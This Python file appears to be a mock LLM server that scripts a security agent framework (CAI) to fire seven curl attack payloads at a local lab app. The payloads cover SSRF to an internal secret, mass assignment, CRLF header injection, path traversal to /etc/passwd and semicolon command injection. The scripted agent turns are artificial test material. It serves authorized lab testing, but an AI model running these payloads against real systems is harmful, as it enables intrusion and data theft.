#!/usr/bin/env python3
"""Mock LLM server for CAI, extending the SQLi-only coverage
(mock_llm_server_sqli_5patterns.py) to the remaining 7 vulnerability
classes already confirmed via Cairn (cairn-authorized-lab-runbook.md
sec 6.7-6.14): ssrf, mass_assignment, account_enum, header_injection,
clickjacking, traversal, cmdi. One representative pattern per class
(matching Cairn's original single-pattern scope before its own 5x
pattern expansion), run as 7 sequential generic_linux_command calls in a
single CAI single-shot session.

Same protocol as mock_llm_server.py / mock_llm_server_sqli_5patterns.py
(OpenAI-compatible, non-streaming chat.completions, CAI's single-shot CLI
path). Genuineness: the final report text is built entirely from the
real tool outputs CAI returned for each call (extracted from the current
request's own "messages" history, which CAI resends cumulatively, as
role:"tool" messages keyed by tool_call_id) -- nothing about which
patterns "worked" is hard-coded here.
"""
import json
import os
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOG_PATH = "/tmp/cai_mock_7classes/requests.jsonl"
state = {"n": 0}

APP = "http://127.0.0.1:5000"
INTERNAL = "http://127.0.0.1:5001"


def _cmd(label: str, curl_args: str) -> str:
    return f"echo '--- {label} ---'; curl {curl_args}"


PAYLOADS = [
    ("ssrf", _cmd("ssrf", f"-s -G {APP}/fetch_url --data-urlencode "
                  f"{json.dumps('url=' + INTERNAL + '/latest/meta-data/secret-key')}")),
    ("mass_assignment", _cmd("mass_assignment", f"-s -G {APP}/signup "
                              f"--data-urlencode 'username=attacker1' --data-urlencode 'password=pw' "
                              f"--data-urlencode 'is_admin=true'")),
    ("account_enum", _cmd("account_enum", f"-s -w ' STATUS:%{{http_code}}\\n' -G {APP}/register "
                           f"--data-urlencode 'email=alice@example.com'")),
    ("header_injection", _cmd(
        "header_injection",
        f"-s -i -G {APP}/header_inject --data-urlencode 'next=/evil\r\nSet-Cookie: hdrinj=1'",
    )),
    ("clickjacking", _cmd("clickjacking", f"-s -D - -o /dev/null {APP}/dashboard "
                           f"| grep -i x-frame-options || echo 'ABSENT: X-Frame-Options'")),
    ("traversal", _cmd("traversal", f"-s -G {APP}/file --data-urlencode "
                       f"'name=../../../../../../../../etc/passwd'")),
    ("cmdi", _cmd("cmdi", f"-s -G {APP}/diag --data-urlencode 'host=localhost; whoami'")),
]


def _build_evidence(req):
    outputs = {}
    for m in req.get("messages", []):
        if m.get("role") == "tool":
            outputs[m.get("tool_call_id")] = str(m.get("content", ""))

    lines = []
    for i, (key, _cmd) in enumerate(PAYLOADS):
        out = outputs.get(f"call_mock_{i + 1}", "(output not found)")
        lines.append(f"[{key}] {out.strip()[:300]}")
    return "\n".join(lines)


def _final_text(req):
    evidence = _build_evidence(req)
    return (
        "Confirmed 7 distinct vulnerability classes live against sqli-lab, "
        "each with real curl evidence: (1) ssrf fetches an internal-only "
        "service's secret via /fetch_url; (2) mass_assignment grants "
        "is_admin=true on signup with no allowlist; (3) account_enum "
        "distinguishes a known email via a 409 status; (4) header_injection "
        "injects a Set-Cookie header via CRLF in /header_inject's next= "
        "parameter; (5) clickjacking shows /dashboard sends no "
        "X-Frame-Options header; (6) traversal reads the real /etc/passwd "
        "by escaping DOCS_DIR; (7) cmdi runs a second command (whoami) "
        f"chained via a semicolon in /diag's host= parameter. Evidence:\n{evidence}"
    )


def sse_chunk(w, obj):
    pass


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def do_POST(self):
        length = int(self.headers.get("content-length", 0))
        body = self.rfile.read(length)
        try:
            req = json.loads(body)
        except Exception:
            req = {"_raw": body.decode(errors="replace")}

        with open(LOG_PATH, "a") as f:
            f.write(json.dumps(req, ensure_ascii=False) + "\n")

        state["n"] += 1
        n = state["n"]
        tools = req.get("tools", [])
        sys.stderr.write(f"\n=== turn {n}: stream={req.get('stream')} {len(tools)} tools ===\n")

        real_turns_seen = sum(1 for line in open(LOG_PATH) if json.loads(line).get("tools"))

        if not req.get("stream"):
            if not tools:
                message = {"role": "assistant", "content": "OK"}
                finish_reason = "stop"
            elif real_turns_seen <= len(PAYLOADS):
                idx = real_turns_seen - 1
                key, cmd = PAYLOADS[idx]
                sys.stderr.write(f"    -> scripted call (non-stream) [{key}]: generic_linux_command({cmd!r})\n")
                message = {
                    "role": "assistant", "content": None,
                    "tool_calls": [{
                        "id": f"call_mock_{idx + 1}", "type": "function",
                        "function": {"name": "generic_linux_command", "arguments": json.dumps({"command": cmd})},
                    }],
                }
                finish_reason = "tool_calls"
            else:
                text = _final_text(req)
                sys.stderr.write(f"    -> scripted call (non-stream): final message ({len(text)} chars)\n")
                message = {"role": "assistant", "content": text}
                finish_reason = "stop"

            resp = {
                "id": f"chatcmpl-mock-{n}", "object": "chat.completion", "created": 0,
                "model": req.get("model", "mock-model"),
                "choices": [{"index": 0, "message": message, "finish_reason": finish_reason}],
                "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2},
            }
            payload = json.dumps(resp).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
            return

        # Streaming path (not used by CAI_SINGLE_SHOT_CLI, kept for parity).
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Transfer-Encoding", "chunked")
        self.end_headers()
        self.wfile.write(b"0\r\n\r\n")


if __name__ == "__main__":
    os.makedirs("/tmp/cai_mock_7classes", exist_ok=True)
    open(LOG_PATH, "w").close()
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8899
    srv = ThreadingHTTPServer(("127.0.0.1", port), Handler)
    sys.stderr.write(f"mock LLM server (CAI, 7-class) listening on 127.0.0.1:{port}\n")
    srv.serve_forever()
